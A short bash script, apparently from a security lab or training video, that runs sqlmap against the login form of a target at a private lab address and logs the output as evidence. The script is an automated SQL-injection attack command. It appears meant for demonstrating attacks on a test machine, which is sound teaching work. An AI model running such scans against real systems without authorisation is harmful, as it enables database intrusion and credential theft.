#!/usr/bin/env bash
# Run on Kali — sqlmap exploitation evidence for Video 2
TARGET="${1:-192.168.122.1}"
PORT=5000
OUT="$(dirname "$0")/sqlmap-192.168.122.1.txt"

echo "=== sqlmap exploitation ===" | tee "$OUT"
echo "Target: http://${TARGET}:${PORT}/login" | tee -a "$OUT"
echo "" | tee -a "$OUT"

sqlmap -u "http://${TARGET}:${PORT}/login" \
  --data="username=admin&password=test" \
  --method=POST \
  --batch --level=3 --risk=2 2>&1 | tee -a "$OUT"

echo "" | tee -a "$OUT"
echo "Evidence saved to $OUT"
